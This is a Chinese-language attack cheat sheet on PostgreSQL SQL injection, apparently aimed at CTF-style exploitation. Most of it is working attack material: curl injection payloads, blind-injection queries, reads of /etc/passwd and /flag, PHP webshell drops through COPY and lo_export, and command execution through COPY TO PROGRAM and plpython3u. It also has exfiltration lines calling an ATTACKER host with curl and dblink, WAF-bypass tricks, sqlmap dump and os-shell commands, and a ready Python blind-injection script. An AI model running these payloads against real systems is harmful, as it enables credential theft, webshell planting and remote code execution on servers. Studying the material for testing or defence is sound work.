---
title: PostgreSQL 注入
categories: ["web"]
topics: ["PostgreSQL 注入", "pg_read_file 与 pg_ls_dir", "COPY TO PROGRAM 提权", "lo_import/lo_export 大对象"]
signals: ["current_setting", "pg_read_file", "lo_import", "COPY ... TO PROGRAM", "dblink"]
load_when: 报错含 PostgreSQL/PG::、栈里出现 psql/asyncpg/pg 驱动，或需要在 PG 上读文件、写文件、执行命令时加载。
---

# PostgreSQL 注入

> **适用版本**：PostgreSQL 9.x–17.x；默认角色 `pg_read_server_files`/`pg_write_server_files`/`pg_execute_server_program` 自 11 起提供；`pg_read_file` 的 `missing_ok` 4 参数形态为较新版本（需实测）
> **最后更新**：2026-12-05
> **覆盖**：元数据枚举、UNION 与堆叠、`pg_read_file`/`pg_ls_dir` 读文件、`lo_import`/`lo_export`、`COPY ... TO PROGRAM`、`dblink` 外联、错误/时间/布尔盲注、权限判定
> **参考**：PostgreSQL 官方文档（函数与 COPY）、OWASP WSTG、PortSwigger SQLi Cheat Sheet（见文末）

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：PG 的报错风格极有辨识度，几乎一眼可定方言。

- 报错形如 `ERROR: unterminated quoted string at or near "'"`、带 `LINE 1: SELECT ...` 与 `^` 定位符，或 `ERROR: invalid input syntax for type integer: "xxx"`。
- 驱动栈：PHP `pg_query`/`PDO_PGSQL`、Python `psycopg2`/`asyncpg`、Node `pg`、Go `lib/pq`/`pgx`；异常类常为 `psycopg2.errors.SyntaxError`、`asyncpg.exceptions.PostgresSyntaxError`。
- 语法：`--` 后必须有空白；`#` 不是注释；`::` 是类型转换；`$$...$$` 美元引号；`||` 连接；`E'\x41'` 转义串。
- 有 `pg_catalog`；没有 `USE db`，跨库靠 `dblink`/`postgres_fdw`。
- 默认端口 5432；容器常见 `postgres:16-alpine`；配置在 `$PGDATA/postgresql.conf`。

**5 分钟命令清单**

```bash
# 1) 版本 + 当前库 + 当前用户 + 是否超管
curl -s "http://T/?id=1' UNION SELECT 1,version()||'|'||current_database()||'|'||current_user,3-- -"
curl -s "http://T/?id=1' UNION SELECT 1,(SELECT rolsuper::text FROM pg_roles WHERE rolname=current_user),3-- -"
# 2) 表名（PG 没有 group_concat，用 string_agg）
curl -s "http://T/?id=0' UNION SELECT 1,(SELECT string_agg(tablename,'|') FROM pg_tables WHERE schemaname='public'),3-- -"
# 3) 列名
curl -s "http://T/?id=0' UNION SELECT 1,(SELECT string_agg(column_name||':'||data_type,'|') FROM information_schema.columns WHERE table_name='users'),3-- -"
# 4) 堆叠是否可用（PQexec 支持多语句，PHP pg_query 通常放行）
time curl -s "http://T/?id=1';SELECT pg_sleep(3)-- -"
# 5) 文件读权限探针（报错文本直接说明权限层级）
curl -s "http://T/?id=1' UNION SELECT 1,pg_read_file('/etc/passwd'),3-- -"
```

| 现象 | 推断 |
| --- | --- |
| `ERROR: function pg_read_file(unknown) does not exist` | 函数名被过滤成别的 token，或版本极老；换 `pg_catalog.pg_read_file` |
| `must be superuser or have privileges of the pg_read_server_files role` | 函数存在但权限不足，转信息收集方向 |
| `ERROR: could not open file "/etc/passwd"` | 权限够但路径不对（相对 `data_directory`），或容器无该文件 |
| 页面正常但延迟 3 秒 | 堆叠 + `pg_sleep` 可用，时间盲注通道打开 |

## 核心知识点

### 1. 元数据：pg_catalog 与 information_schema 双通道

```sql
SELECT tablename FROM pg_tables WHERE schemaname='public';
SELECT relname, relkind, pg_get_userbyid(relowner) FROM pg_class WHERE relkind IN ('r','v');
SELECT column_name, data_type, column_default
FROM information_schema.columns WHERE table_name='users';
SELECT obj_description('users'::regclass);          -- 表注释常直接写着提示
SELECT proname, prosrc FROM pg_proc WHERE pronamespace='public'::regnamespace;  -- 自定义 UDF
SELECT extname, extversion FROM pg_extension;
```

要点：`pg_class.relkind` 中 `'r'` 普通表、`'v'` 视图、`'m'` 物化视图、`'S'` 序列；`information_schema` 只显示当前用户有权限的对象，"表在 `pg_class` 里却查不到"本身就是权限情报。

### 2. 读文件：pg_read_file / pg_read_binary_file / pg_ls_dir / pg_stat_file

```sql
SELECT pg_read_file('/etc/passwd');                 -- 文本；超管可用绝对路径
SELECT pg_read_file('postgresql.conf', 0, 2000);    -- 偏移+长度，读大文件切片
SELECT pg_read_binary_file('/etc/passwd');          -- bytea，二进制安全
SELECT pg_ls_dir('/');                              -- 列目录
```

权限模型（PG 11+ 默认角色）：`pg_read_file`/`pg_read_binary_file`/`pg_ls_dir`/`pg_stat_file` 需超级用户或 `pg_read_server_files`；`pg_write_server_files` 给 `COPY ... TO '/path'`、`lo_export`；`pg_execute_server_program` 给 `COPY ... PROGRAM`。超级用户可读绝对路径，非超管以 `data_directory` 为根（`..` 穿越在部分版本被拒，需实测）。

### 3. 大对象与写文件：lo_import / lo_export / COPY TO

大对象是 PG 的文件读写原语，`lo_import` 只需读权限、`lo_export` 只需写权限，可绕过语句级限制：

```sql
SELECT lo_import('/etc/passwd');                              -- 返回 oid，如 16384
SELECT convert_from(lo_get(16384),'UTF8');                    -- 读回
SELECT lo_export(16384,'/var/www/html/x.php');                -- 导出
SELECT lo_export(lo_from_bytea(0,'<?php system($_GET[0]);?>'::bytea),'/var/www/html/s.php');
SELECT lo_put(16384, 0, 'AAAA'::bytea);                       -- 分块写
-- 更短的写文件链（需 pg_write_server_files）
COPY (SELECT '<?php system($_GET[0]);?>') TO '/var/www/html/s.php';
```

导出文件属主是 `postgres`，权限位受 umask 影响；Web 目录 403 时先 `pg_stat_file` 确认存在，再考虑权限位或换目录。

### 4. 命令执行：COPY ... TO/FROM PROGRAM 与 dblink

```sql
-- 需超管或 pg_execute_server_program
COPY (SELECT '') TO PROGRAM 'id > /tmp/o.txt';
COPY (SELECT '') TO PROGRAM 'curl http://ATTACKER/$(whoami)';
-- 回显通道：让程序输出读进表
CREATE TABLE tmp_out(line text);
COPY tmp_out FROM PROGRAM 'id';
SELECT * FROM tmp_out;
-- dblink：外联另一台 PG（安装 dblink 需超管，非 trusted 扩展）
CREATE EXTENSION IF NOT EXISTS dblink;
SELECT dblink_connect('host=ATTACKER port=5432 dbname=x user=x password=x');
SELECT dblink_exec('host=ATTACKER dbname=x user=x', 'CREATE TABLE pwn(x text)');
```

报错判读：`must be superuser or have privileges of the pg_execute_server_program role`（权限边界，别再试）；`program "id" failed`/`could not execute server process`（命令跑了但退出码非 0，或 alpine 无 bash，改 `sh -c`）。无 `dblink` 时替代：`postgres_fdw`、`COPY ... TO PROGRAM 'curl'`、主机名解析触发 DNS。

### 5. 盲注：布尔、报错、时间

**布尔**（PG 布尔严格，`'1'=1` 不成立，注意显式转换）：

```sql
1' AND substr(current_database(),1,1)='p'-- -
1' AND ascii(substr((SELECT string_agg(tablename,',') FROM pg_tables),1,1))>80-- -
```

**报错**（错误页回显时，值会原样出现在报错里）：

```sql
1' AND 1=CAST((SELECT current_database()) AS int)-- -
-- ERROR: invalid input syntax for type integer: "appdb"
1' AND 1=CAST((SELECT string_agg(tablename,'|') FROM pg_tables) AS int)-- -
1' AND 1=(SELECT 1/0)-- -                     -- 仅判真假，不泄露值
```

**时间**：

```sql
1';SELECT pg_sleep(5)-- -
1' AND (SELECT 1 FROM pg_sleep(5)) IS NULL-- -    -- 子查询形态，绕对 ; 的过滤
1' AND CASE WHEN (SELECT substr(current_database(),1,1)='p') THEN pg_sleep(5) ELSE pg_sleep(0) END IS NULL-- -
```

## 攻击链与解题流程

### Step 1 定方言与注入类型

**目的**：确认是 PG，确认回显类型（UNION/报错/时间），测出列数。
**命令**
```bash
curl -s "http://T/?id=1'" | grep -iE "postgres|psycopg|LINE 1|syntax error at or near"
curl -s "http://T/?id=1' ORDER BY 1-- -"                                  # 递增到 out of range
curl -s "http://T/?id=1' UNION SELECT NULL,NULL-- -"
curl -s "http://T/?id=1' AND 1=CAST(version() AS int)-- -"                # 错误回显探针
```
**前提**：注入点可访问；`'` 改变语义。
**失败分支**：`'` 无反应 → 试数字型 `1 AND 1=1`、试 `1)` 闭合括号、试 `%27` 二次编码；`ORDER BY` 报错但 UNION 正常 → 目标有 `LIMIT` 包装，改用 UNION 定列。

### Step 2 枚举与权限判定

**目的**：先确定"我能做什么"再决定读文件、写文件还是只拖库——PG 权限分层严格，方向选错会浪费大量时间。
**命令**
```sql
SELECT current_user, session_user, version();
SELECT rolsuper FROM pg_roles WHERE rolname=current_user;
SELECT pg_has_role(current_user,'pg_read_server_files','member'),
       pg_has_role(current_user,'pg_write_server_files','member'),
       pg_has_role(current_user,'pg_execute_server_program','member');
SELECT datname FROM pg_database;
SELECT string_agg(tablename,'|') FROM pg_tables WHERE schemaname NOT IN ('pg_catalog','information_schema');
```
**前提**：UNION 或报错通道至少一个可用。
**失败分支**：`pg_roles` 不可读 → 用 `current_setting('is_superuser')`（返回 `on`/`off`）；`pg_has_role` 不存在（老版本）→ `SELECT usesuper FROM pg_user WHERE usename=current_user`。

### Step 3 取数据

**目的**：一次请求尽量拿全凭据/flag。
**命令**
```sql
0' UNION SELECT 1,(SELECT string_agg(username||':'||password,'|') FROM users),3-- -
0' UNION SELECT 1,(SELECT row_to_json(t)::text FROM (SELECT * FROM users LIMIT 1) t),3-- -  -- 一行多列打包
0' UNION SELECT 1,substr((SELECT string_agg(tablename,'|') FROM pg_tables),1,200),3-- -       -- 大结果切片
```
**前提**：`string_agg`/`row_to_json` 可用（9.x 起均有）。
**失败分支**：结果被 HTML 转义导致 JSON 引号变形 → `encode(convert_to(...,'UTF8'),'hex')` 输出纯 hex；响应有长度上限 → 先 `length()` 测总长再 `substr` 分段。

### Step 4 升级：读写文件

**目的**：从"读数据"到"读服务器文件/落地 WebShell"。
**命令**
```sql
SELECT pg_read_file('/etc/passwd');
SELECT convert_from(lo_get(lo_import('/flag')),'UTF8');
1';COPY (SELECT '<?php system($_GET[0]);?>') TO '/var/www/html/s.php'-- -
1';SELECT lo_export(lo_from_bytea(0,'<?php system($_GET[0]);?>'::bytea),'/var/www/html/s.php')-- -
```
**前提**：对应角色权限；目标目录对 `postgres` 用户可写。
**失败分支**：`must be superuser` → 放弃写文件，转 `dblink` 外联或纯数据窃取；`Permission denied` → 换 `/tmp`、`/var/lib/postgresql/`、上传目录；写进去但 404 → 路径不在 Web 根，先 `pg_ls_dir('/var/www')` 确认真实目录名。

### Step 5 命令执行与横向

**目的**：拿 shell 或跳到内网另一台库。
**命令**
```sql
1';COPY (SELECT '') TO PROGRAM 'id > /tmp/out'-- -
1';CREATE TABLE o(l text);COPY o FROM PROGRAM 'id';-- -
CREATE EXTENSION plpython3u;
CREATE FUNCTION f() RETURNS text AS $$ import os; return os.popen('id').read() $$ LANGUAGE plpython3u;
SELECT f();
SELECT dblink_connect('host=10.0.0.5 port=5432 dbname=postgres user=postgres password=postgres');
```
**前提**：堆叠可用（`COPY` 不能出现在 UNION 里）；`plpython3u` 需目标已装该语言包（`postgresql-plpython3-16`）。
**失败分支**：`COPY` 语法错 → 堆叠被禁，改 `lo_export` 单语句；`could not access file "$libdir/plpython3"` → 语言包未装，转 `COPY TO PROGRAM` 或放弃 RCE。

## 常见变体与绕过

| 维度 | 变体 | 对策 |
| --- | --- | --- |
| 关键字 WAF | `pg_read_file` 被拦 | `pg_catalog.pg_read_file`、`"pg_read_file"` 双引号；标识符内注释无效，改用 `lo_import` |
| 空白 | 空格过滤 | `/**/`（PG 可嵌套）、`%09`、括号 `SELECT(1)` |
| 引号 | 单引号被转义 | `$$users$$`、`$q$users$q$`；数字型注入；`chr(117)||chr(115)||...` |
| 类型 | 布尔/整型严格 | `'1'` 与 `1` 不隐式相等，比较前 `::int`/`::text` |
| 堆叠 | `;` 被丢 | asyncpg 预处理、部分 ORM 只许单语句；用 UNION 或 `AND (SELECT ...)` 子查询 |
| 权限 | 非超管 | 只用 `information_schema` 可见对象；`lo_import` 走 `pg_read_server_files` |
| 出网 | 无 HTTP 出网 | `dblink_connect` 触发 DNS；`COPY ... PROGRAM 'nslookup x.ATTACKER'`（容器未必有 nslookup） |
| 编码 | UTF-8 校验 | `convert_from(...,'LATIN1')` 或 `encode(...,'base64')` 规避非法字节 |

补充：`E'\x41'` 与 `U&'\0041'` 是两条常被 WAF 漏掉的字面量形态；`quote_ident`/`quote_literal` 配合 `EXECUTE` 可做二次注入。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本要求 | 用途 | 备注 |
| --- | --- | --- | --- |
| sqlmap | ≥ 1.7 | 自动探测/UNION/堆叠/文件读写 | `--dbms=PostgreSQL`，文件读写内部走 lo_* |
| psql | 与目标大版本接近 | 本地复现语法、验证函数签名 | `psql -h T -U u -d d` |
| psycopg2 | 2.9+ | 盲注脚本 | `cursor.execute` 默认单语句 |
| Docker | 任意 | 起同版本靶场 | `docker run --rm -e POSTGRES_PASSWORD=x -p 5432:5432 postgres:16` |

```bash
sqlmap -u "http://T/?id=1" --dbms=PostgreSQL --technique=UE --batch --dbs
sqlmap -u "http://T/?id=1" --dbms=PostgreSQL -D appdb --tables --dump
sqlmap -u "http://T/?id=1" --dbms=PostgreSQL --file-read=/etc/passwd
sqlmap -u "http://T/?id=1" --dbms=PostgreSQL --os-shell        # 需堆叠 + 权限
```

```python
#!/usr/bin/env python3
# pg_blind.py —— 布尔盲注 + 二分，带重试
import sys, time, requests

URL, PARAM, TRUE_HINT = "http://T/", "id", "Welcome"

def cond(expr: str) -> bool:
    payload = f"1' AND ({expr})-- -"
    for _ in range(3):
        try:
            return TRUE_HINT in requests.get(URL, params={PARAM: payload}, timeout=10).text
        except requests.RequestException:
            time.sleep(0.5)
    return False

def extract(expr: str, maxlen: int = 64) -> str:
    out = ""
    for pos in range(1, maxlen + 1):
        lo, hi = 0, 127
        while lo < hi:
            mid = (lo + hi) // 2
            if cond(f"ascii(substr(({expr}),{pos},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        if lo == 0:
            break
        out += chr(lo)
        print(f"\r{out}", end="", flush=True)
    return out

if __name__ == "__main__":
    expr = sys.argv[1] if len(sys.argv) > 1 else "(SELECT string_agg(tablename,'|') FROM pg_tables)"
    print("baseline:", cond("1=1"), cond("1=2"))
    print("\nresult:", extract(expr))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 MySQL 的 `group_concat`/`limit n,m` | `function group_concat(unknown) does not exist` | 改 `string_agg(x,'|')`、`LIMIT n OFFSET m` |
| 以为 `'1'=1` 成立 | 条件恒假，盲注全 False | `SELECT '1'::int=1` 显式转换后再比 |
| `pg_read_file` 直接写绝对路径 | `could not open file`（非超管） | 先 `current_setting('data_directory')`，用相对路径 |
| 只读权限下猛试 `COPY TO PROGRAM` | 每次都 `must be superuser` | 先 `pg_has_role(...,'pg_execute_server_program','member')` |
| 认为堆叠一定可用 | `;` 后语句静默丢弃 | 用 `SELECT pg_sleep(3)` 看响应耗时 |
| 把库当 schema 查 | `table_schema='db'` 查不到 | PG schema 是 `public`，库在 `pg_database` |
| 时间盲注用 `sleep()` | `function sleep(integer) does not exist` | 用 `pg_sleep`/`pg_sleep_for` |

## 进阶方向

1. **默认角色矩阵**：把 `pg_read_server_files`、`pg_write_server_files`、`pg_execute_server_program`、`pg_signal_backend`、`pg_monitor` 的原语整理成"给定角色能做什么"的判定树。
2. **扩展供应链**：`plpython3u`/`plperlu`/`plsh` 的安装条件，`shared_preload_libraries` 写 `postgresql.conf` + `pg_reload_conf()` 的持久化路径。
3. **大对象页级布局**：`pg_largeobject` 每页 2KB 的存储特征与 `lo_export` 时间差，可用于无回显时的隐蔽信道。
4. **容器内横向**：`postgres` 用户对 `/var/run/docker.sock`、`/proc/1/root` 的可达性，配合 `COPY TO PROGRAM` 做容器内跳板。
5. **防御演进**：`pg_hba.conf` 的 `trust`、`scram-sha-256`、最小化 `GRANT` 之后剩下的注入面（多半只剩数据窃取与 `pg_sleep`）。

## 参考来源

1. PostgreSQL 官方 — 字符串函数（string_agg/substr/ascii） — https://www.postgresql.org/docs/current/functions-string.html（访问于 2026-12-05）
2. PostgreSQL 官方 — 服务器文件访问函数（pg_read_file/pg_ls_dir/pg_stat_file） — https://www.postgresql.org/docs/current/functions-admin.html（访问于 2026-12-05）
3. PostgreSQL 官方 — 大对象（lo_import/lo_export/lo_get/lo_from_bytea） — https://www.postgresql.org/docs/current/lo-funcs.html（访问于 2026-12-05）
4. PostgreSQL 官方 — COPY（含 PROGRAM 子句） — https://www.postgresql.org/docs/current/sql-copy.html（访问于 2026-12-05）
5. PostgreSQL 官方 — dblink 扩展 — https://www.postgresql.org/docs/current/contrib-dblink-connect.html（访问于 2026-12-05）
6. PostgreSQL 官方 — 预定义角色 — https://www.postgresql.org/docs/current/predefined-roles.html（访问于 2026-12-05）
7. OWASP — WSTG: Testing for SQL Injection — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection（访问于 2026-12-05）
8. PortSwigger — SQL injection cheat sheet — https://portswigger.net/web-security/sql-injection/cheat-sheet（访问于 2026-12-05）
